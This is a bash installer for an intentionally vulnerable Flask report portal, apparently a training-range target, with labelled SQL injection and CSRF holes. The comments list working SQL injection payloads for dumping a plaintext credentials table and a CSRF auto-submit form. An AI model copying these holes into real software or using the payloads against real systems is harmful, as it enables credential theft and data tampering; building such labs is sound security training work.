#!/usr/bin/env bash
# =============================================================================
# webappscript.sh — Internal Analytics Report Portal
# Set      : PostgreSQL Set
# Port     : 3000
# Service  : analytics-portal.service
# Stack    : Python 3 / Flask / SQLite
#
# Vulnerabilities:
#   [Server-Side] SQL Injection (UNION-based + Error-based)
#     Endpoint : GET /reports/run?report_id=<value>
#     Vector   : The report_id parameter is interpolated directly into an
#                SQL query via Python f-string with no parameterisation.
#                The underlying SQLite database contains a 'credentials'
#                table with plaintext passwords.
#     PoC:
#       /reports/run?report_id=1 UNION SELECT 1,username,password,4,5 FROM credentials--
#         → Dumps username/password from credentials table
#       /reports/run?report_id=1 AND 1=2 UNION SELECT 1,name,sql,4,5 FROM sqlite_master--
#         → Dumps table schema
#       /reports/run?report_id=1 OR 1=1--
#         → Returns all report rows (auth bypass pattern)
#       Error-based: /reports/run?report_id=1 AND CAST((SELECT password FROM
#         credentials LIMIT 1) AS INTEGER)--
#
#   [Client-Side] Cross-Site Request Forgery (CSRF)
#     Endpoint : POST /reports/schedule
#     Vector   : The schedule endpoint accepts a POST with no CSRF token,
#                no Origin/Referer validation, and no SameSite cookie.
#                Any page the victim visits silently schedules, modifies,
#                or deletes reports on their behalf.
#     PoC HTML : <form action="http://target:3000/reports/schedule" method="POST">
#                  <input name="report_id" value="1">
#                  <input name="action"    value="delete">
#                </form>
#                <script>document.forms[0].submit()</script>
# =============================================================================

set -euo pipefail

APP_NAME="analytics-portal"
APP_PORT=3000
APP_DIR="/opt/${APP_NAME}"
SERVICE_FILE="/etc/systemd/system/${APP_NAME}.service"
LOG_FILE="/var/log/${APP_NAME}-setup.log"

exec > >(tee -a "${LOG_FILE}") 2>&1
echo "[$(date '+%F %T')] ===== ${APP_NAME} Setup Started ====="

[[ $EUID -ne 0 ]] && { echo "[ERROR] Run as root."; exit 1; }

export DEBIAN_FRONTEND=noninteractive
apt-get update -qq
apt-get install -y -qq python3 python3-pip
pip3 install flask 

mkdir -p "${APP_DIR}/data"

cat > "${APP_DIR}/app.py" << 'PYAPP'
#!/usr/bin/env python3
"""Internal Analytics Report Portal — Business Intelligence & Reporting"""

import os, sqlite3
from flask import (Flask, request, render_template_string,
                   redirect, url_for, g)
from markupsafe import Markup

app      = Flask(__name__)
BASE_DIR = os.path.dirname(os.path.abspath(__file__))
DB_PATH  = os.path.join(BASE_DIR, 'data', 'analytics.db')

def get_db():
    db = getattr(g, '_db', None)
    if db is None:
        db = g._db = sqlite3.connect(DB_PATH)
        db.row_factory = sqlite3.Row
    return db
@app.teardown_appcontext
def close_db(e): getattr(g,'_db',None) and g._db.close()

def init_db():
    os.makedirs(os.path.dirname(DB_PATH), exist_ok=True)
    c = sqlite3.connect(DB_PATH)
    c.execute('''CREATE TABLE IF NOT EXISTS reports (
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        name TEXT, category TEXT, owner TEXT,
        query_desc TEXT, schedule TEXT, active INTEGER DEFAULT 1,
        last_run TEXT, ts DATETIME DEFAULT CURRENT_TIMESTAMP)''')
    c.execute('''CREATE TABLE IF NOT EXISTS report_data (
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        report_id INTEGER, col1 TEXT, col2 TEXT,
        col3 TEXT, col4 TEXT, col5 TEXT)''')
    c.execute('''CREATE TABLE IF NOT EXISTS credentials (
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        username TEXT, password TEXT,
        role TEXT, notes TEXT)''')
    c.execute('''CREATE TABLE IF NOT EXISTS schedule_log (
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        report_id INTEGER, action TEXT,
        ts DATETIME DEFAULT CURRENT_TIMESTAMP)''')

    if c.execute('SELECT COUNT(*) FROM reports').fetchone()[0] == 0:
        c.executemany('INSERT INTO reports(name,category,owner,query_desc,schedule) VALUES(?,?,?,?,?)',[
            ('Monthly Revenue Summary',   'Finance',    'Daniel Okafor', 'Total revenue and cost breakdown by region for the current month',       'Monthly'),
            ('Active User Count',         'Product',    'Rachel Kim',    'Daily active users and session counts across all product tiers',         'Daily'),
            ('Infrastructure Cost Report','Operations', 'Marcus Lee',    'AWS and on-prem infrastructure spend vs budget for current quarter',     'Weekly'),
            ('Security Incident Summary', 'Security',   'Tom Bradley',   'Open, closed, and escalated incidents by severity for current quarter', 'Weekly'),
            ('Payroll Processing Report', 'HR/Finance', 'Sarah Holt',    'Headcount, salary totals, and payroll changes for current pay period',  'Monthly'),
        ])
    if c.execute('SELECT COUNT(*) FROM report_data').fetchone()[0] == 0:
        c.executemany('INSERT INTO report_data(report_id,col1,col2,col3,col4,col5) VALUES(?,?,?,?,?,?)',[
            (1,'North','£284,000','£201,000','£83,000','Q2-2024'),
            (1,'South','£196,000','£148,000','£48,000','Q2-2024'),
            (1,'East', '£142,000','£108,000','£34,000','Q2-2024'),
            (2,'2024-06-01','1284','847','312','3.2'),
            (2,'2024-06-02','1301','891','328','3.4'),
            (3,'AWS EC2','£8,240','£9,000','-£760','over budget'),
            (3,'On-Prem','£4,100','£4,500','-£400','under review'),
            (4,'P1','0','0','0','resolved'),
            (4,'P2','2','5','3','active'),
            (5,'IT Ops','12','£1,020,000','£85,000','current'),
        ])
    if c.execute('SELECT COUNT(*) FROM credentials').fetchone()[0] == 0:
        c.executemany('INSERT INTO credentials(username,password,role,notes) VALUES(?,?,?,?)',[
            ('db_admin',      'DbAdm1n2024!',       'database_admin',    'Primary DB admin — do not share'),
            ('postgres',      'PgSup3rUs3r!',       'superuser',         'PostgreSQL superuser (range)'),
            ('svc_analytics', 'Analytics$vc99',     'service_account',   'Analytics pipeline service account'),
            ('reporting_ro',  'R3port1ng#2024',     'read_only',         'Read-only reporting user'),
            ('etl_user',      'ETL@Pipeline2024',   'etl_service',       'ETL pipeline — Airflow integration'),
        ])
    c.commit(); c.close()

ACC = '#7c3aed'

BASE = '''<!DOCTYPE html><html lang="en"><head>
<meta charset="UTF-8"><title>Analytics Portal | Corp Reporting</title>
<style>
*{box-sizing:border-box;margin:0;padding:0}
body{font-family:Arial,sans-serif;background:#0e0a1f;color:#e2e8f0;min-height:100vh}
.top{background:#18103a;padding:12px 24px;display:flex;align-items:center;
     justify-content:space-between;border-bottom:2px solid #7c3aed}
.top h1{font-size:17px;color:#a78bfa;letter-spacing:1px}
.top span{font-size:12px;color:#4a406a}
nav{background:#18103a;padding:8px 24px;display:flex;gap:14px;border-bottom:1px solid #2d1f5e}
nav a{color:#c4b5fd;text-decoration:none;font-size:13px;padding:4px 10px;border-radius:3px}
nav a:hover{background:#7c3aed;color:#fff}
.wrap{padding:22px;max-width:1150px;margin:0 auto}
.card{background:#18103a;border:1px solid #2d1f5e;border-radius:5px;padding:18px;margin-bottom:18px}
.card h2{font-size:14px;color:#a78bfa;margin-bottom:11px;border-bottom:1px solid #2d1f5e;padding-bottom:7px}
table{width:100%;border-collapse:collapse;font-size:13px}
th{background:#0e0a1f;padding:7px 9px;text-align:left;color:#c4b5fd}
td{padding:6px 9px;border-bottom:1px solid #2d1f5e;vertical-align:top}
tr:hover td{background:#0e0a1f}
.b{padding:2px 7px;border-radius:3px;font-size:11px;font-weight:bold}
.active-b{background:#14532d;color:#4ade80}.inactive-b{background:#1c1917;color:#78716c}
.cat{display:inline-block;padding:1px 6px;border-radius:2px;font-size:11px;background:#2d1f5e;color:#c4b5fd}
input,select,textarea{background:#0e0a1f;color:#e2e8f0;border:1px solid #2d1f5e;
  padding:7px;border-radius:4px;width:100%;font-size:13px;margin-top:3px}
button{background:#7c3aed;color:#fff;border:none;padding:7px 16px;
       border-radius:4px;cursor:pointer;font-size:13px;margin-top:8px}
button.sm{padding:3px 8px;font-size:11px;margin:0;margin-left:4px}
label{font-size:12px;color:#c4b5fd;display:block;margin-top:10px}
pre{background:#0e0a1f;padding:12px;border-radius:4px;font-size:12px;
    white-space:pre-wrap;word-break:break-all;max-height:300px;overflow:auto;
    border:1px solid #2d1f5e;margin-top:8px;color:#ddd6fe}
.err{background:#2d0a0a;border:1px solid #7f1d1d;padding:10px;border-radius:4px;
     font-size:12px;color:#fca5a5;margin-top:8px;font-family:monospace}
a{color:#7c3aed}
.footer{text-align:center;padding:14px;color:#2d1f5e;font-size:11px;
        border-top:1px solid #2d1f5e;margin-top:18px}
</style></head><body>
<div class="top"><h1>&#9670; Analytics Report Portal</h1>
<span>Corp Reporting &bull; Business Intelligence &bull; Internal</span></div>
<nav>
  <a href="/">Reports</a>
  <a href="/reports/run?report_id=1">Run Report</a>
  <a href="/schedule">Schedule</a>
</nav>
<div class="wrap">BODY</div>
<div class="footer">Analytics Portal &mdash; Corp Reporting &mdash; Internal Use Only</div>
</body></html>'''

def render(body): return BASE.replace('BODY', body)

@app.route('/')
def index():
    reps = get_db().execute('SELECT * FROM reports ORDER BY id').fetchall()
    rows = ''.join(
        f'<tr>'
        f'<td>{r["id"]}</td>'
        f'<td><a href="/reports/run?report_id={r["id"]}">{r["name"]}</a></td>'
        f'<td><span class="cat">{r["category"]}</span></td>'
        f'<td>{r["owner"]}</td>'
        f'<td>{r["schedule"]}</td>'
        f'<td><span class="b {"active-b" if r["active"] else "inactive-b"}">'
        f'{"active" if r["active"] else "inactive"}</span></td>'
        f'<td>{r["last_run"] or "Never"}</td>'
        f'</tr>'
        for r in reps
    )
    body = f'''<div class="card"><h2>Available Reports</h2>
    <table><tr><th>#</th><th>Name</th><th>Category</th><th>Owner</th>
    <th>Schedule</th><th>Status</th><th>Last Run</th></tr>
    {rows}</table></div>'''
    return render(body)

@app.route('/reports/run')
def run_report():
    report_id = request.args.get('report_id', '1')
    rows      = []
    error     = None
    report    = None

    # ----------------------------------------------------------------
    # VULNERABILITY: SQL Injection (UNION-based + Error-based)
    # The report_id parameter is concatenated directly into the SQL
    # query without parameterisation, escaping, or type validation.
    # The credentials table in the same database contains plaintext
    # passwords for database accounts.
    #
    # PoC — UNION extraction:
    #   /reports/run?report_id=1 UNION SELECT 1,username,password,role,notes FROM credentials--
    #   → Returns all rows from credentials table mixed into report output
    #
    # PoC — boolean dump (all rows):
    #   /reports/run?report_id=1 OR 1=1--
    #   → Returns ALL report_data rows from all reports
    #
    # PoC — schema discovery:
    #   /reports/run?report_id=1 AND 1=2 UNION SELECT 1,name,sql,4,5 FROM sqlite_master--
    #   → Lists all table names and CREATE TABLE statements
    #
    # PoC — error-based credential leak:
    #   /reports/run?report_id=1 AND CAST((SELECT password FROM credentials LIMIT 1) AS INTEGER)--
    #   → SQLite error message contains the password value
    # ----------------------------------------------------------------
    try:
        db   = get_db()
        meta = db.execute(f'SELECT * FROM reports WHERE id = {report_id}').fetchone()
        if meta:
            report = meta
            rows   = db.execute(
                f'SELECT col1,col2,col3,col4,col5 FROM report_data WHERE report_id = {report_id}'
            ).fetchall()
            db.execute(
                'UPDATE reports SET last_run = CURRENT_TIMESTAMP WHERE id = ?',
                (report_id,)
            )
            db.commit()
    except Exception as ex:
        # Error messages disclosed — aids error-based SQLi
        error = str(ex)

    error_html = Markup(f'<div class="err">Query error: {error}</div>') if error else ''

    if report:
        data_rows = ''.join(
            f'<tr><td>{r["col1"]}</td><td>{r["col2"]}</td><td>{r["col3"]}</td>'
            f'<td>{r["col4"]}</td><td>{r["col5"]}</td></tr>'
            for r in rows
        ) or '<tr><td colspan="5" style="color:#4a406a">No data available for this report.</td></tr>'
        result_html = Markup(f'''
        <div class="card"><h2>Results: {report["name"]}</h2>
        <p style="font-size:12px;color:#c4b5fd;margin-bottom:8px">
          Category: <span class="cat">{report["category"]}</span> &bull;
          Owner: {report["owner"]} &bull; Query: {report["query_desc"]}
        </p>
        <table><tr><th>Col 1</th><th>Col 2</th><th>Col 3</th><th>Col 4</th><th>Col 5</th></tr>
        {data_rows}</table></div>''')
    else:
        result_html = Markup('<div class="card"><h2>No Results</h2><p style="color:#4a406a">Report not found or no data.</p></div>')

    body = f'''{error_html}{result_html}
    <div class="card"><h2>Run a Report</h2>
    <form method="GET" action="/reports/run">
      <label>Report ID</label>
      <input type="text" name="report_id" value="{report_id}" placeholder="Enter report ID (1–5)">
      <button type="submit">Run</button>
    </form></div>'''
    return render(body)

@app.route('/schedule')
def schedule_view():
    logs = get_db().execute('SELECT * FROM schedule_log ORDER BY id DESC LIMIT 10').fetchall()
    reps = get_db().execute('SELECT id, name FROM reports ORDER BY id').fetchall()
    rep_opts = ''.join(f'<option value="{r["id"]}">{r["id"]} — {r["name"]}</option>' for r in reps)
    log_rows = ''.join(
        f'<tr><td>{l["id"]}</td><td>{l["report_id"]}</td><td>{l["action"]}</td><td>{l["ts"]}</td></tr>'
        for l in logs
    ) or '<tr><td colspan="4" style="color:#4a406a">No schedule actions yet.</td></tr>'

    body = f'''
    <div class="card">
      <h2>Schedule Report Action</h2>
      <form method="POST" action="/reports/schedule">
        <label>Report</label>
        <select name="report_id">{rep_opts}</select>
        <label>Action</label>
        <select name="action">
          <option value="run_now">Run Now</option>
          <option value="pause">Pause</option>
          <option value="resume">Resume</option>
          <option value="delete">Delete</option>
        </select>
        <button type="submit">Apply</button>
      </form>
    </div>
    <div class="card"><h2>Schedule Log</h2>
    <table><tr><th>#</th><th>Report ID</th><th>Action</th><th>Time</th></tr>
    {log_rows}</table></div>'''
    return render(body)

@app.route('/reports/schedule', methods=['POST'])
def schedule_action():
    # ----------------------------------------------------------------
    # VULNERABILITY: Cross-Site Request Forgery (CSRF)
    # No CSRF token is generated or validated. No Origin or Referer
    # header is checked. No SameSite cookie attribute is set.
    # Any page the victim visits can silently POST to this endpoint
    # and perform schedule actions (including DELETE) on any report.
    #
    # PoC (attacker-hosted page):
    #   <form action="http://target:3000/reports/schedule" method="POST">
    #     <input name="report_id" value="1">
    #     <input name="action"    value="delete">
    #   </form>
    #   <script>document.forms[0].submit()</script>
    #
    # Impact:
    #   - Delete all scheduled reports → disrupts business intelligence
    #   - Pause critical reports (payroll, security incidents)
    #   - Trigger forced re-run of expensive queries → DoS
    # ----------------------------------------------------------------
    report_id = request.form.get('report_id', '')
    action    = request.form.get('action', 'run_now')
    db        = get_db()

    if action == 'delete':
        db.execute('UPDATE reports SET active=0 WHERE id=?', (report_id,))
    elif action == 'pause':
        db.execute('UPDATE reports SET active=0 WHERE id=?', (report_id,))
    elif action == 'resume':
        db.execute('UPDATE reports SET active=1 WHERE id=?', (report_id,))

    db.execute('INSERT INTO schedule_log(report_id,action) VALUES(?,?)',
               (report_id, action))
    db.commit()
    return redirect(url_for('schedule_view'))

if __name__ == '__main__':
    init_db()
    app.run(host='0.0.0.0', port=3000, debug=False)
PYAPP

python3 << 'INIT'
import sqlite3,os
DB='/opt/analytics-portal/data/analytics.db'
os.makedirs(os.path.dirname(DB),exist_ok=True)
c=sqlite3.connect(DB)
c.execute('''CREATE TABLE IF NOT EXISTS reports(id INTEGER PRIMARY KEY AUTOINCREMENT,
name TEXT,category TEXT,owner TEXT,query_desc TEXT,schedule TEXT,active INTEGER DEFAULT 1,
last_run TEXT,ts DATETIME DEFAULT CURRENT_TIMESTAMP)''')
c.execute('''CREATE TABLE IF NOT EXISTS report_data(id INTEGER PRIMARY KEY AUTOINCREMENT,
report_id INTEGER,col1 TEXT,col2 TEXT,col3 TEXT,col4 TEXT,col5 TEXT)''')
c.execute('''CREATE TABLE IF NOT EXISTS credentials(id INTEGER PRIMARY KEY AUTOINCREMENT,
username TEXT,password TEXT,role TEXT,notes TEXT)''')
c.execute('''CREATE TABLE IF NOT EXISTS schedule_log(id INTEGER PRIMARY KEY AUTOINCREMENT,
report_id INTEGER,action TEXT,ts DATETIME DEFAULT CURRENT_TIMESTAMP)''')
if c.execute('SELECT COUNT(*) FROM reports').fetchone()[0]==0:
    c.executemany('INSERT INTO reports(name,category,owner,query_desc,schedule) VALUES(?,?,?,?,?)',[
        ('Monthly Revenue Summary','Finance','Daniel Okafor','Revenue breakdown by region for current month','Monthly'),
        ('Active User Count','Product','Rachel Kim','DAU and session counts across product tiers','Daily'),
        ('Infrastructure Cost Report','Operations','Marcus Lee','AWS and on-prem spend vs budget','Weekly'),
        ('Security Incident Summary','Security','Tom Bradley','Open and closed incidents by severity','Weekly'),
        ('Payroll Processing Report','HR/Finance','Sarah Holt','Headcount and salary totals for current period','Monthly')])
if c.execute('SELECT COUNT(*) FROM report_data').fetchone()[0]==0:
    c.executemany('INSERT INTO report_data(report_id,col1,col2,col3,col4,col5) VALUES(?,?,?,?,?,?)',[
        (1,'North','£284,000','£201,000','£83,000','Q2-2024'),
        (1,'South','£196,000','£148,000','£48,000','Q2-2024'),
        (2,'2024-06-01','1284','847','312','3.2'),
        (3,'AWS EC2','£8,240','£9,000','-£760','over budget'),
        (4,'P2 Incidents','2','5','3','active')])
if c.execute('SELECT COUNT(*) FROM credentials').fetchone()[0]==0:
    c.executemany('INSERT INTO credentials(username,password,role,notes) VALUES(?,?,?,?)',[
        ('db_admin','DbAdm1n2024!','database_admin','Primary DB admin'),
        ('postgres','PgSup3rUs3r!','superuser','PostgreSQL superuser'),
        ('svc_analytics','Analytics$vc99','service_account','Analytics pipeline'),
        ('reporting_ro','R3port1ng#2024','read_only','Reporting read-only user'),
        ('etl_user','ETL@Pipeline2024','etl_service','ETL pipeline — Airflow')])
c.commit();c.close();print('[OK] Database initialised.')
INIT

chmod -R 755 "${APP_DIR}"; chown -R root:root "${APP_DIR}"

cat > "${SERVICE_FILE}" << UNIT
[Unit]
Description=Corp Analytics Report Portal
After=network.target
[Service]
Type=simple
WorkingDirectory=${APP_DIR}
ExecStart=/usr/bin/python3 ${APP_DIR}/app.py
Restart=on-failure
RestartSec=5
[Install]
WantedBy=multi-user.target
UNIT

systemctl daemon-reload
systemctl enable "${APP_NAME}.service" --quiet
systemctl start  "${APP_NAME}.service"
sleep 2
systemctl is-active --quiet "${APP_NAME}.service" && \
    echo -e "\n======================================================\n  SERVICE NAME : ${APP_NAME}.service\n  PORT         : ${APP_PORT}\n  STATUS       : $(systemctl is-active ${APP_NAME}.service)\n======================================================" || \
    { journalctl -u "${APP_NAME}.service" -n 15 --no-pager; exit 1; }
